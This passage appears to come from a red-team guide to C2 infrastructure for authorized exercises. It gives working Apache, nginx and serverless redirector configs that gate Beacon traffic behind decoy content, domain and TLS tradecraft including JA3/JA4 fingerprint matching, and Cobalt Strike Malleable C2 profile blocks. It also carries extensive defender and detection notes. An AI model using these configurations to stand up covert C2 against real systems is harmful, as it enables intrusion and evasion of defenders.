echo | openssl s_client -connect channel.example-operation.invalid:443 -servername channel.example-operation.invalid 2>/dev/null | openssl x509 -noout -subject -ext subjectAltName
```

Validate configuration syntax before every reload:

```bash
sudo apachectl configtest
sudo systemctl reload apache2
```

`apachectl configtest` reporting `Syntax OK` is the
documented pre-reload check; a redirector that fails it
after an edit stays on the old configuration only if
the reload is withheld — never restart blindly during
an exercise window.

### Apache redirector failure modes

- A missing `[P]` flag turns a proxy rule into a
  redirect or a local path, either leaking the design
  or breaking the channel in ways the logs show only
  indirectly.
- Rewrite rules in per-directory context (`.htaccess`
  or `Directory` blocks) behave differently from
  server-context rules, including how the path prefix
  is matched; redirector rules belong in the virtual
  host, where the behaviour tested is the behaviour
  deployed.
- `ProxyPreserveHost On` passes the channel Host to
  the backend, which profile-based backends may
  require; with it off, the backend sees its own name,
  which some profiles reject.
  Either way, the choice is recorded and tested.
- Log rotation that compresses and deletes on the
  redirector can destroy evidence mid-exercise;
  align rotation with the log-shipping cadence.

## Deep dive: nginx reverse-proxy redirectors

nginx is the other mainstream redirector stack.
Its model differs from Apache's: configuration is a
tree of server and location blocks, matching is by
location selection rules rather than a rewrite chain,
and proxying is configured per location with explicit
header handling.
The example below is a complete working server block
with the same profile discipline as the Apache build:
forward the profile, answer the rest locally, log
everything, leak nothing.

### Complete nginx redirector

```nginx
server {
    listen 443 ssl;
    server_name channel.example-operation.invalid;

    ssl_certificate /etc/letsencrypt/live/channel.example-operation.invalid/fullchain.pem;
    ssl_certificate_key /etc/letsencrypt/live/channel.example-operation.invalid/privkey.pem;

    access_log /var/log/nginx/redirector-access.log combined;
    error_log /var/log/nginx/redirector-error.log warn;

    # Do not disclose the nginx version.
    server_tokens off;

    root /var/www/decoy;

    # Profile location: exact prefix, header gate inside.
    location /updates/ {
        # Gate on the profile User-Agent. A request that
        # fails the gate receives a local 404 and is
        # never proxied.
        if ($http_user_agent != "ExerciseAgent/1.0") {
            return 404;
        }

        proxy_pass https://team-server.internal.invalid;
        proxy_http_version 1.1;
        proxy_set_header Host $host;
        proxy_set_header X-Real-IP $remote_addr;
        proxy_set_header X-Forwarded-For $proxy_add_x_forwarded_for;
        proxy_set_header X-Forwarded-Proto $scheme;
        proxy_ssl_server_name on;
        proxy_ssl_name team-server.internal.invalid;
    }

    # Everything else is decoy content.
    location / {
        try_files $uri $uri/ =404;
    }
}
```

Documented semantics the build relies on:

- Location selection prefers the longest matching
  prefix for prefix locations, so `/updates/` wins
  over `/` for profile paths.
- `proxy_pass` with a URI part replaces the matched
  location portion; without a URI part, the original
  request URI passes unchanged.
  The block above uses the no-URI form, so the
  backend receives the full original path.
- `proxy_set_header` defines what the backend sees.
  Anything not set is inherited or defaulted; the
  build must verify, by backend log inspection, that
  no redirector-internal values leak and that the
  headers the profile needs are present.
- The `if` directive inside a location is documented
  to have surprising interactions with other
  directives; nginx's own documentation warns about
  this.
  The gate above uses `if` only with `return`, which
  is the safe documented pattern.
  Builds that need richer conditions should evaluate
  them with `map` at the `http` level instead.

### Header gating with map

The `map` form evaluates once per request and keeps
location blocks declarative:

```nginx
map $http_user_agent $profile_ua {
    default 0;
    "ExerciseAgent/1.0" 1;
}

map $request_uri $profile_path {
    default 0;
    ~^/updates/ 1;
}

server {
    listen 443 ssl;
    server_name channel.example-operation.invalid;

    ssl_certificate /etc/letsencrypt/live/channel.example-operation.invalid/fullchain.pem;
    ssl_certificate_key /etc/letsencrypt/live/channel.example-operation.invalid/privkey.pem;

    access_log /var/log/nginx/redirector-access.log combined;
    error_log /var/log/nginx/redirector-error.log warn;
    server_tokens off;
    root /var/www/decoy;

    location /updates/ {
        if ($profile_ua = 0) {
            return 404;
        }
        proxy_pass https://team-server.internal.invalid;
        proxy_http_version 1.1;
        proxy_set_header Host $host;
        proxy_set_header X-Forwarded-For $proxy_add_x_forwarded_for;
        proxy_ssl_server_name on;
        proxy_ssl_name team-server.internal.invalid;
    }

    location / {
        try_files $uri $uri/ =404;
    }
}
```

Test and reload follow the same discipline as Apache:

```bash
sudo nginx -t
sudo systemctl reload nginx
curl -s -o /dev/null -w "%{http_code}\n" \
  -A "ExerciseAgent/1.0" \
  https://channel.example-operation.invalid/updates/checkin
curl -s -o /dev/null -w "%{http_code}\n" \
  -A "Mozilla/5.0" \
  https://channel.example-operation.invalid/updates/checkin
```

`nginx -t` is the documented configuration test; a
failed test must block the reload, for the same
reason as on the Apache side.

### Apache or nginx: the comparative verdict

Design reviews should record a verdict, not a taste:

- Teams fluent in Apache's rule language express
  multi-condition profile matching more directly in
  mod_rewrite.
- nginx location and `map` structure reads more
  clearly to reviewers who did not write it, which
  matters when a defender must audit the rules from
  the ground-truth pack.
- Both stacks leak identically when misconfigured:
  through error pages, redirect locations, and
  certificates.
  The stack choice does not change the separation
  tests; it changes who must be able to read the
  rules during the exercise.
- Choose the stack the operation can patch, log,
  and explain.
  An unfamiliar stack run from a copied snippet is
  a liability whichever logo it carries.

## Deep dive: CDN-fronted and serverless redirectors

Two redirector variants replace the operator's own
front host with someone else's edge.

### CDN-fronted redirectors

In this pattern the channel domain's DNS points at a
content delivery network, and the CDN fetches matching
requests from an origin — the redirector or the team
server itself.

What the pattern genuinely provides:

- The target side connects to CDN addresses shared
  with large volumes of ordinary traffic.
- The CDN terminates TLS with a certificate it manages
  for the channel domain.
- Edge rules on some CDNs can filter by path, header,
  or geography before a request reaches the origin.

What it costs and risks:

- The CDN is a third party inside the channel.
  Its logs are ground truth the operation does not
  hold; its acceptable-use terms govern the exercise;
  its abuse desk can end the channel without asking.
  All three facts belong in the scope record.
- Caching must be disabled or precisely controlled
  for channel paths.
  A cached tasking response served to the wrong agent
  — or a cached result — is both an operational
  failure and a detection artefact.
- Edge rule languages are proprietary and change;
  the exact rules are inventory, exported and filed
  with the build record, not remembered.
- The origin still needs the separation discipline
  of any redirector, plus origin lockdown: the origin
  should accept connections only from the CDN's
  published ranges or an authenticated pull
  mechanism, or the CDN layer adds cost without
  separation.

A CDN front is not domain fronting.
Fronting abused the mismatch between the TLS name
and the routed host on a shared platform; a CDN
front uses the operator's own domain on the CDN,
with the operator's own certificate and origin.
The distinction is the subject of the domain-fronting
deep dive, and blurring it in a design review is a
finding in itself.

### Serverless redirectors

A serverless redirector is a function — on a cloud
provider's function platform — that receives the
request, evaluates the profile match in code, forwards
matching requests to the team server, and answers the
rest itself.

Properties:

- Nothing listens when there are no requests; the
  inventory item is a function, its trigger, and its
  execution role, not a host.
- The provider's request logs and the function's own
  structured logs are the redirector logs; retention
  is a provider setting that must be configured, not
  a file the operator ships.
- Cold starts add latency to the first request after
  an idle period, which interacts with beacon timing:
  the agent sees variable response times that the
  design record should attribute correctly.
- The function's execution role is a credential with
  a blast radius.
  It needs permission to do its forwarding work and
  nothing else; a redirector function holding broad
  account permissions repeats, in cloud form, the
  open-proxy mistake.

The forwarding logic itself is ordinary code.
In outline, for a documented function runtime, the
handler performs exactly the redirector decision:

```python
import json
import urllib.request

PROFILE_PREFIX = "/updates/"
PROFILE_AGENT = "ExerciseAgent/1.0"
BACKEND = "https://team-server.internal.invalid"

def handler(event, context):
    headers = {k.lower(): v for k, v in event.get("headers", {}).items()}
    path = event.get("rawPath", "/")
    if not path.startswith(PROFILE_PREFIX):
        return {"statusCode": 404,
                "headers": {"Content-Type": "text/plain"},
                "body": "Not Found"}
    if headers.get("user-agent") != PROFILE_AGENT:
        return {"statusCode": 404,
                "headers": {"Content-Type": "text/plain"},
                "body": "Not Found"}
    request = urllib.request.Request(
        BACKEND + path,
        method=event.get("requestContext", {}).get("http", {}).get("method", "GET"),
        data=(event.get("body") or "").encode() or None,
    )
    for name in ("user-agent", "content-type"):
        if name in headers:
            request.add_header(name, headers[name])
    with urllib.request.urlopen(request) as response:
        return {"statusCode": response.status,
                "headers": {"Content-Type": response.headers.get("Content-Type", "application/octet-stream")},
                "body": response.read().decode("utf-8", "replace")}
```

This handler shape — event in, decision, forward or
answer, structured response out — is the documented
contract of function-backed HTTP endpoints on the
major platforms; the trigger, packaging, and role
differ per provider and are configured in the
provider's own tooling, which the build record cites.
Query strings, binary bodies, and multi-value headers
need the provider-specific handling the platform
documents; the exercise build must test those cases
if the profile uses them.

### Choosing the front

| Front | Inventory unit | Log owner | Ends when |
|---|---|---|---|
| Own host, Apache or nginx | Host plus configuration | Operation | Host deleted, records removed |
| CDN front | Domain, edge rules, origin | Provider plus operation | Rules removed, domain detached |
| Serverless function | Function, trigger, role | Provider plus operation | Function and role deleted |

Every row must be closable by the teardown owner
without another team's help.
A front the operation cannot fully delete is a front
the operation must not build.

## Deep dive: Domain fronting — how it worked, how it ended

Domain fronting is the technique this skill is most
often asked about and the one where honesty matters
most, because a large body of older writing still
describes it as a living option.
It is not, on the major platforms that made it famous.
This deep dive explains the mechanism precisely —
defenders still need it — then documents the platform
changes that ended it, then names what replaced it.

### The mechanism

Three names are involved in an HTTPS request:

- The DNS name the client resolves.
- The Server Name Indication, or SNI, sent in clear
  text in the TLS handshake's ClientHello, naming the
  service the client claims to be contacting.
- The HTTP Host header, sent inside the encrypted
  tunnel, naming the service the client actually
  wants.

Fronting exploited platforms where many unrelated
customers shared one TLS front layer:

1. The client resolved and connected to the shared
   front, sending an SNI naming a permitted,
   innocuous customer property of the platform — the
   front domain.
2. The front terminated TLS based on the SNI.
3. Inside the tunnel, the client sent a Host header
   naming its own property hosted on the same
   platform.
4. The platform routed by the Host header, delivering
   the request to the operator's property while any
   on-path observer saw only a connection to the
   front domain.

The observer's view and the platform's routing
disagreed, and that disagreement was the technique.
It was used by privacy tools to reach blocked services
and by malware and state actors to hide C2 behind
reputable platform names — which is why the platforms
acted.

### The 2018 changes that ended it on the majors

Two platform changes, both in 2018, are the documented
turning point:

- Google disabled domain fronting on App Engine in
  April 2018, changing the platform so that the SNI
  and the routed application could no longer be
  mismatched in the way the technique required.
  The change broke fronting-dependent circumvention
  tools that had relied on Google infrastructure, and
  Google stated the feature had never been an
  intended one.
- Amazon made corresponding changes on CloudFront in
  2018, enforcing consistency between the TLS name
  and the distribution a request routes to, and
  CloudFront subsequently added explicit protections
  against cross-distribution request mismatch.

Other major CDNs and clouds adopted equivalent
consistency enforcement in the same period or after.
The direction of travel was one-way: platform
operators treated SNI-to-Host mismatch across
customers as an abuse vector and closed it.

Signal's experience is the documented public marker
of the era: the messaging service had used fronting
through major platforms to resist national blocking,
and its developers wrote publicly about the 2018
changes ending that approach and forcing a move to
other censorship-resistance strategies.
Tor's meek transport, which had used fronting through
major CDNs, likewise had to migrate between providers
as each closed the mismatch, and its history is a
record of the technique's shrinking habitat.

### The current state, stated plainly

- On Google Cloud, Amazon CloudFront, Microsoft
  Azure's front-door services, and the other major
  CDNs, classic domain fronting as described above
  does not work.
  Configuration attempts produce certificate errors,
  routing errors, or delivery to the SNI-named
  property — not to the mismatched Host.
- Residual fronting-like behaviour occasionally
  surfaces on smaller or misconfigured platforms and
  in research on edge cases.
  These are transient findings, not a design basis:
  they close without notice, and building on another
  platform's misconfiguration is exactly the
  unagreed third-party abuse the authorization rules
  forbid.
- Any current guide, profile, or tool default that
  assumes fronting through a major CDN will work is
  out of date.
  In an exercise design review, a fronting proposal
  naming a major platform is rejected on currency
  grounds before it is even rejected on scope
  grounds.

### What replaced it

Operators who once reached for fronting now combine
ordinary, agreed mechanisms:

- Their own domains on CDNs, configured normally —
  the CDN-fronted redirector of the previous deep
  dive — accepting that the domain is attributable
  to the operation and burnable.
- Encrypted Client Hello, discussed below, which
  changes what on-path observers see of the SNI for
  ordinary connections without any routing mismatch.
- Reputable-looking infrastructure earned the slow
  way: aged domains, correct categorization, and
  consistent TLS, covered in the domain-operations
  deep dive.

None of these makes traffic appear to belong to an
unrelated famous service.
That capability is what died in 2018, and no honest
current technique restores it on the majors.

### Encrypted Client Hello: the neighbouring change

Encrypted Client Hello, or ECH, encrypts the inner
ClientHello — including the true SNI — inside an
outer ClientHello addressed to a public name the
hosting provider publishes.
It is a privacy standard-track mechanism, deployed
by major browsers and CDNs for ordinary web traffic.

For defenders, ECH changes the visibility ledger:

- Passive SNI observation loses the inner name where
  ECH is genuinely in use.
- DNS-based signals grow in relative importance,
  because the queries that fetch ECH configuration
  (HTTPS resource records) are themselves observable
  where resolver logs exist.
- Egress control moves toward destination and
  behaviour, and away from name matching alone.

ECH is not fronting: routing follows the encrypted
inner name to its own service, and no other
customer's property is impersonated.
Exercises must not describe ECH use as fronting in
reports; the mechanisms, the abuse history, and the
defences differ.

### Fronting: defender notes

- Historical fronting is detected retrospectively by
  the same mismatch that defined it: TLS records
  naming one property with content, certificates, or
  behaviour belonging to another, visible where TLS
  inspection or platform logs exist.
- On current majors, attempted fronting produces
  errors; a host repeatedly generating SNI-Host
  mismatch errors at an inspecting proxy is a hunting
  lead for outdated tooling or malware.
- Egress policy must not treat a famous SNI as
  automatic trust — that policy failure was
  fronting's real accomplice, and it remains
  exploitable by simpler means: any disreputable
  service can still be reached at its own name if
  the name alone earns passage.
- Teach the 2018 history in analyst training so old
  threat-intelligence descriptions of fronting are
  read as history, not as current tradecraft.

## Deep dive: Domain operations

The domain is the channel's public name and its most
durable indicator.
Servers are replaced in minutes; a domain carries its
registration date, its history, and its reputation
into every log it touches.
Domain operations is the discipline of acquiring,
preparing, watching, and retiring that name inside
the rules: the operation owns the domain, registers
it truthfully to the infrastructure owner, and never
misrepresents its purpose to third parties.

### Registration tradecraft within the rules

- Register under the infrastructure owner named in
  the scope record, with contact details that work.
  A domain the owner cannot recover, renew, or
  delete is an inventory failure at birth.
- Choose the registrar for operational properties:
  API access for record automation, two-factor
  authentication on the account, transfer locks, and
  a deletion path the teardown owner has tested.
- Choose the name for the exercise's needs:
  pronounceable, unremarkable, and free of any real
  brand's mark or confusing similarity.
  Impersonation of a real brand is out of scope by
  the authorization rules, full stop — including
  look-alike spellings.
- Register early relative to the exercise window.
  A domain registered the same morning it starts
  receiving beacon traffic hands defenders a
  timeline correlation for free, and hands the
  exercise an avoidable realism problem: real
  services are rarely born the hour they are used.
- Record everything at registration: registrar,
  account, registration and expiry dates, nameserver
  delegation, DNSSEC state, and the renewal setting.
  Auto-renew left on for a burned exercise domain
  is a small, classic teardown miss.

### Aging: what it does and does not do

Domain age appears in trust decisions because
defensive products and analysts use registration
date as one weak signal among many.

Honest accounting of aging:

- Time alone changes only the date arithmetic.
  A domain registered a year ago and never used has
  an old date and no history — no content, no mail,
  no traffic baseline.
- Products that score "newly seen" or "newly
  registered" domains typically work on windows of
  days to weeks after registration or first
  observation, so the practical benefit of early
  registration is escaping the newest brackets, not
  acquiring a reputation.
- Purchased aged domains inherit their history,
  including prior abuse, prior categorization, and
  prior blocklist entries.
  The due diligence — archive history, blocklist
  checks, categorization lookup — is the same work
  as vetting any other asset, and a dirty history
  discovered mid-exercise is a burn event.

### Categorization services

Web categorization services assign domains to
content categories that proxies then allow or block
by policy.
For an exercise domain the operative facts are:

- A new domain starts uncategorized, and many
  enterprise proxies block or challenge uncategorized
  destinations by policy.
  The channel may fail not because anyone detected
  the exercise but because the category gate is
  closed by default.
- Categorization is requested from the services the
  client's proxy actually uses, truthfully
  describing the site the domain actually serves —
  which is why the decoy content matters: the domain
  should genuinely serve the innocuous site its
  category claims, to anyone who visits outside the
  profile paths.
- Category changes take time and differ per service;
  the build schedule must allow for them, and the
  ground-truth pack should record the category each
  relevant service held during the window.
- Misrepresenting the domain's purpose to obtain a
  softer category is deception of a third party and
  is forbidden by the authorization rules, however
  common the shortcut is in adversary reporting.

### Reputation and burn signals

A domain is burned when defenders — the client's or
the world's — can no longer be expected to treat its
traffic as unremarkable.
Signals, in roughly the order an operator learns of
them:

| Signal | Source | Meaning |
|---|---|---|
| Client proxy blocks the domain | Exercise feedback and agent failures | The exercise's own detection succeeded; record it as a result |
| Category changed to a security class | Categorization lookup | A service has associated the domain with the exercise or with abuse |
| Blocklist or threat-feed listing | Feed and blocklist checks the operation runs on itself | The domain is now an indicator in other people's defences |
| Registrar or host abuse contact | Mail to the infrastructure owner | A third party has reported the domain; the stop conditions may already be engaged |
| Scanning and probing volume spikes | Redirector logs | The domain has been published or indexed somewhere; assume the profile is being mapped |
| Certificate or DNS changes the operation did not make | Monitoring diff | Possible compromise of registrar or DNS account; halt and investigate |

Burn response follows the lifecycle rules in the
final deep dive: a block by the exercise's own
defenders is a result to record, not a problem to
route around, and rotation to a fresh domain is a
scope-visible decision, never a silent reflex.

### DNS records for the channel domain

A minimal, honest record set for a web channel
domain typically includes:

- `A` and `AAAA` records for the channel host name
  pointing at the redirector or CDN.
- The delegation records created by the registrar.
- Mail records only if the domain genuinely sends
  or receives mail for the exercise; decorative mail
  configuration that impersonates an established
  sender does the domain no good and the report no
  favours.
- A CAA record naming the certificate authority the
  operation uses, which both constrains issuance and
  gives defenders a clean ground-truth fact.

Every record is inventory.
Teardown removes the records, releases or parks the
domain per the recorded decision, and verifies with
an external lookup that resolution has actually
ceased — DNS caches mean "deleted" and "gone" are
separated by the TTLs the operation itself set.

## Deep dive: The TLS layer — certificates and fingerprints

TLS is where the channel's identity is proven, logged,
and fingerprinted.
Two independent disciplines meet here: certificate
operations, which keep the channel working and
accountable, and handshake fingerprinting, which lets
either side recognize the other's TLS implementation
from the shape of its opening messages.

### Certificate provisioning for exercise domains

Public certificates for owned domains are obtained
from a public certificate authority, in practice most
often via the ACME protocol.
The two mainstream ACME clients are certbot, from the
Electronic Frontier Foundation, and acme.sh, a shell
implementation.
Both are documented; both automate issuance and
renewal; the commands below are their standard forms.

Issuance with certbot, standalone challenge, for a
redirector whose web service is not yet running:

```bash
sudo certbot certonly --standalone \
  -d channel.example-operation.invalid \
  --agree-tos \
  -m infra-owner@example-operation.invalid \
  --non-interactive
```

Issuance with certbot using an already-running web
server's challenge directory:

```bash
sudo certbot certonly --webroot \
  -w /var/www/decoy \
  -d channel.example-operation.invalid \
  --agree-tos \
  -m infra-owner@example-operation.invalid \
  --non-interactive
```

Issuance with acme.sh, standalone:

```bash
acme.sh --issue \
  -d channel.example-operation.invalid \
  --standalone
```

Installing an acme.sh-issued certificate to the paths
a web server reads, with a reload command:

```bash
acme.sh --install-cert \
  -d channel.example-operation.invalid \
  --key-file /etc/nginx/ssl/channel.key \
  --fullchain-file /etc/nginx/ssl/channel.fullchain.pem \
  --reloadcmd "systemctl reload nginx"
```

Renewal and its verification:

```bash
sudo certbot renew --dry-run
sudo certbot certificates
acme.sh --renew -d channel.example-operation.invalid
acme.sh --list
```

Operational rules that keep certificates boring:

- Renewal is automated at build time and its timer
  or cron entry is inventory; a channel that dies of
  an expired certificate mid-exercise teaches
  defenders nothing except that the operation could
  not run a calendar.
- Public certificates have public records.
  Every issuance appears in certificate transparency
  logs within hours, naming the domain.
  Plan as if the domain becomes publicly enumerable
  the moment its first certificate issues — because
  it does — and see the detection deep dive on
  transparency monitoring.
- Wildcard certificates reduce issuance events and
  widen the blast radius of one private key.
  Prefer per-host certificates for exercise assets
  unless the design record justifies otherwise.
- Private keys live on the asset that uses them,
  with file permissions restricted to the service
  account, and are destroyed with the asset.
  A key copied to operator workstations for
  convenience is a key the teardown cannot account
  for.
- Self-signed certificates on internet-facing
  channel endpoints are a detection gift: they are
  rare in legitimate web traffic, they are the
  documented default artefact of several frameworks'
  hasty setups, and they tell any scanner the host
  was not built like a real service.
  Team-server-internal links may use an internal
  authority where the design says so; the public
  face uses public issuance.

### Certificate transparency as an operational fact

Certificate transparency, defined in RFC 6962 and
its successors, is an append-only public log of
issued certificates.
Monitors — public services and defenders' own —
watch the logs for names of interest.

Consequences an operator must internalize:

- There is no quiet way to obtain a public
  certificate.
  Issuance is publication.
- The first certificate for an exercise domain
  starts a public clock: any monitoring party can
  correlate issuance time with first-seen traffic.
- Subdomain names on certificates are equally
  public; putting profile names or internal host
  names on a public certificate publishes the
  design.
  Keep certificates to the names the public face
  genuinely needs.

Consequences a defender should exploit are covered
in the detection deep dives: transparency monitoring
is one of the cheapest early-warning systems for new
infrastructure, including an exercise's own.

### JA3: client fingerprinting

JA3 is a method, published by Salesforce researchers
in 2017 and widely implemented since, for
fingerprinting a TLS client from its ClientHello.
It collects five fields, in order:

- The TLS version.
- The list of offered cipher suites, as their
  numeric codes.
- The list of extensions, as their numeric codes.
- The list of supported elliptic curves.
- The list of elliptic-curve point formats.

The method's documented preprocessing:

- GREASE values — the reserved random-looking
  values modern clients insert to prevent protocol
  ossification — are removed before hashing, so
  they do not randomize the fingerprint.
- The five lists are joined into one string in a
  defined format, and the MD5 hash of that string
  is the JA3 fingerprint.

What JA3 does and does not prove:

- A JA3 value identifies a TLS implementation and
  configuration family — this browser build, that
  library with those options — not a user and not
  a program's intent.
- Many programs share a JA3; some programs change
  JA3 per release or per configuration.
- An agent whose TLS stack produces a JA3 never
  seen from any legitimate application in the
  environment is conspicuous in exactly the way a
  rare process making network calls is conspicuous:
  rarity is the signal, and environment baselines
  give it meaning.

### JA3S and the server side

JA3S applies the same idea to the server's
ServerHello: the chosen version, cipher, and
extensions, hashed by the same method.
The pair — a client's JA3 with a server's JA3S —
characterizes a client-server combination more
narrowly than either alone, and defenders use the
pair to recognize known framework defaults talking
to known framework listeners.
Operators must therefore treat the team server's
TLS choices, made through its redirector or its own
configuration, as part of the profile: the server
side has a fingerprint too.

### JA4 and the successor family

JA4, published by FoxIO in 2023 as part of the JA4+
family, was designed to answer JA3's growing pains:

- It is structured and partly human-readable,
  encoding protocol, TLS version, whether SNI is
  present, and counts of ciphers and extensions,
  followed by truncated hashes of the sorted cipher
  and extension lists.
- Sorting makes it robust to clients that randomize
  extension order — a behaviour that made raw JA3
  values multiply for the same client.
- The family extends the approach to related
  fingerprints for HTTP, SSH, and other protocols
  under the JA4+ umbrella.

The practical guidance is current-state honesty:
JA3 remains the most widely deployed in existing
tooling and intelligence, JA4 is the more robust
design and is spreading, and a modern ground-truth
pack records both where the sensors support them.

### Profile matching: making the agent's TLS ordinary

"Ordinary" is an empirical claim about a specific
environment, and the work is measurement:

1. Baseline the environment's common clients.
   The proxy or sensor's records show which JA3 and
   JA4 values the fleet's browsers and sanctioned
   applications actually produce.
2. Measure the agent's values in the lab with the
   same sensors.
   A packet capture of the agent's ClientHello,
   run through the same fingerprinting the
   defenders use, is the only honest source.
3. Compare like with like.
   An agent on a server should be compared with the
   server's sanctioned agents and updaters, not
   with workstation browsers; mismatch against the
   wrong baseline produces false comfort or false
   alarm.
4. Where the framework allows the TLS client to be
   configured — cipher and extension selection,
   or use of the operating system's TLS stack —
   prefer configurations that land inside the
   measured baseline, and record the resulting
   fingerprints as ground truth.
5. Re-measure after any framework, library, or
   operating-system update on either side.
   Fingerprints drift silently with versions.

Two dishonest shortcuts are forbidden by the
no-gimmick discipline this library follows:

- Claiming a profile "matches the browser" without
  the measured fingerprints of both.
- Treating a matched JA3 as invisibility.
  Fingerprinting is one layer; timing, destination,
  and process context remain, and the report must
  weigh all of them.

### TLS version and cipher hygiene

- Offer modern TLS versions — 1.2 and 1.3 — with
  the operating system's or server's maintained
  defaults as the starting point.
  Hand-tuned exotic cipher lists create exotic
  JA3S values and exotic failure modes in equal
  measure.
- TLS 1.3 encrypts more of the handshake, including
  the certificate, which reduces passive visibility
  of the server name on the certificate — but SNI
  remains visible unless ECH is in play, and the
  destination address always remains.
- Session resumption and ticket behaviour change
  handshake shapes between first and later
  connections; ground truth should note whether
  the sensor sees full or resumed handshakes for
  the channel, because fingerprint coverage differs.

### TLS layer: build checklist

- [ ] Public issuance via ACME for every public
      face; issuance treated as publication.
- [ ] Renewal automated, tested with a dry run,
      and entered in the inventory.
- [ ] Certificate names limited to the public
      face's real names.
- [ ] Agent JA3 and JA4 measured in the lab and
      recorded; server JA3S measured likewise.
- [ ] Baseline comparison done against the right
      host class, with the method written down.
- [ ] Private keys placed, permissioned, and
      scheduled for destruction with their assets.

## Deep dive: Cobalt Strike Malleable C2 profile language

Malleable C2 is Cobalt Strike's documented profile
language for shaping Beacon's network traffic and
parts of its in-memory behaviour.
It is covered here at language level — the real
syntax, block by block — because defenders meet these
profiles in the wild and in exercises, and because a
profile is the single most complete piece of ground
truth an operator can hand over.
Everything in this deep dive follows Cobalt Strike's
published Malleable C2 documentation.
The profile values shown are a complete, internally
consistent teaching profile for an authorized
exercise, using the operation's own recorded domain
values in a real build.

### Profile structure

A profile is a text file of statements:

- Global `set` statements configure Beacon-wide
  options.
- Named blocks — `http-get`, `http-post`,
  `http-stager`, `dns-beacon`, `https-certificate`,
  `http-config`, and others — configure one aspect.
- Inside the HTTP blocks, `client` and `server`
  sub-blocks describe the two directions separately.
- Data is moved through transform statements that
  encode it and place it into the request or
  response.

The team server validates the profile at load.
Cobalt Strike also ships the `c2lint` utility, which
checks a profile for errors and reports problems
without starting the server:

```bash
./c2lint exercise.profile
```

A profile that passes `c2lint` is syntactically
loadable.
It is not thereby a good profile: lint checks the
language, not whether the shaped traffic matches
the service it claims to resemble or the exercise's
own documentation of it.

### Global settings

The documented global options an exercise profile
most often sets:

| Statement | Meaning |
|---|---|
| `set sleeptime "60000";` | Milliseconds Beacon waits between check-ins; here 60 seconds |
| `set jitter "20";` | Percentage by which the sleep is randomly varied; here up to 20 percent |
| `set useragent "Mozilla/5.0 ...";` | The User-Agent string Beacon's HTTP requests carry |
| `set sample_name "exercise-beacon";` | Name recorded for the profile's samples in the team server's reporting |
| `set data_store_size "16777216";` | Size in bytes of Beacon's internal data store in profiles that use it |
| `set host_stage "true";` | Whether Beacon stages are hosted by the listener; disabling changes staging behaviour and must match the design |

Statements end with semicolons.
Values are quoted strings, including numbers.
These two facts cause a large share of profile
errors in practice, and `c2lint` output is the
first place to look.

Sleep and jitter are treated mathematically in the
beacon-behaviour deep dive.
In profile terms the essential point is that these
two lines are the channel's timing fingerprint in
embryo: every analytic in the detection deep dives
traces back to them.

### The http-get block

`http-get` describes how Beacon asks for tasking.

A complete documented example:

```
http-get {
    set uri "/updates/checkin";
    set verb "GET";
    client {
        header "Accept" "*/*";
        header "Host" "channel.example-operation.invalid";
        metadata {
            base64;
            prepend "session=";
            header "Cookie";
        }
    }
    server {
        header "Server" "nginx";
        header "Content-Type" "application/json";
        output {
            base64;
            print;
        }
    }
}
```

Reading the block:

- `set uri` names the request path.
  Multiple URIs may be listed, space-separated, in
  one quoted string; Beacon chooses among them.
- `set verb` chooses GET or POST for the check-in
  exchange; the default is GET.
- In `client`, `header` statements add or set
  request headers.
- The `metadata` sub-block is the transform chain
  for Beacon's metadata — the bundle that identifies
  the Beacon and carries its state.
  Here it is base64-encoded, prefixed with
  `session=`, and placed into the `Cookie` header.
- In `server`, `header` statements shape the team
  server's responses.
- The server `output` sub-block transforms tasking
  data; here it is base64-encoded and placed into
  the response body by the `print` terminator.

### The http-post block

`http-post` describes how Beacon returns results.

```
http-post {
    set uri "/updates/result";
    set verb "POST";
    client {
        header "Accept" "*/*";
        header "Content-Type" "application/octet-stream";
        header "Host" "channel.example-operation.invalid";
        id {
            base64url;
            parameter "id";
        }
        output {
            base64;
            print;
        }
    }
    server {
        header "Server" "nginx";
        header "Content-Type" "text/html";
        output {
            mask;
            base64;
            print;
        }
    }
}
```

Reading the block:

- The `id` sub-block transforms Beacon's session
  identifier; here it is base64url-encoded and
  carried in the `id` URI parameter.
- The client `output` sub-block transforms result
  data; here it is base64-encoded and printed into
  the request body.
- The server `output` here first masks the tasking
  with a random key, then base64-encodes it.
  Transform order is execution order, and the
  receiving side reverses it; a profile whose two
  sides disagree produces a channel that connects
  and never tasks — a failure the lab test exists
  to catch before the window opens.

### Data transforms: the documented vocabulary

Transform chains are built from a small, fixed
vocabulary.
Encoding and framing steps:

| Step | Effect |
|---|---|
| `base64;` | Encode with standard base64 |
| `base64url;` | Encode with the URL-safe base64 alphabet |
| `netbios;` | Encode each byte as two lowercase letters in the range a-p style NetBIOS encoding |
| `netbiosu;` | The uppercase variant of NetBIOS encoding |
| `mask;` | XOR the data with a random 4-byte key prepended to the output |
| `prepend "text";` | Place the given text before the data |
| `append "text";` | Place the given text after the data |
| `strrep "a" "b";` | Replace occurrences of one string with another, in stage transforms |

Termination steps end a chain by placing the data:

| Terminator | Placement |
|---|---|
| `header "Name";` | Into the named HTTP header |
| `parameter "name";` | Into the named URI parameter |
| `uri-append;` | Appended to the request URI |
| `print;` | Into the HTTP body |

Rules the language enforces and reviewers check:

- A transform chain ends with exactly one
  termination step.
- `prepend` and `append` build the surrounding
  dressing — the fixed text that makes the encoded
  value sit inside a plausible header, parameter,
  or body.
  That dressing is constant across requests, and
  constant strings around high-entropy values are
  a documented hunting pattern: the dressing that
  blends the value in also frames it for a
  signature.
- Metadata, ID, and output chains are independent;
  a profile may carry metadata in a cookie, the ID
  in a parameter, and output in the body, as the
  examples above do.
- The same vocabulary shapes `http-stager` and the
  DNS profile parts, with placement options that
  fit those transports.

### The http-stager block

`http-stager` shapes the requests that fetch a
stage — the larger Beacon payload — when staging
is in use.

```
http-stager {
    set uri_x86 "/updates/pkg32";
    set uri_x64 "/updates/pkg64";
    client {
        header "Accept" "*/*";
        header "Host" "channel.example-operation.invalid";
    }
    server {
        header "Server" "nginx";
        header "Content-Type" "application/octet-stream";
        output {
            prepend "\x90\x90";
            print;
        }
    }
}
```

The `prepend` in a stager output historically
carries architecture padding; the documented point
for defenders is that staged payloads have their
own URIs and their own response shape, distinct
from check-in traffic, and a ground-truth pack that
omits the stager URIs omits the loudest requests
the channel makes.

### The http-config block

`http-config` sets HTTP behaviour that applies
across the profile's exchanges:

```
http-config {
    set trust_x_forwarded_for "true";
    header "X-Frame-Options" "SAMEORIGIN";
}
```

- `trust_x_forwarded_for` tells the team server to
  record the `X-Forwarded-For` address as the
  Beacon's source — correct behind the exercise's
  own redirector, which sets that header, and wrong
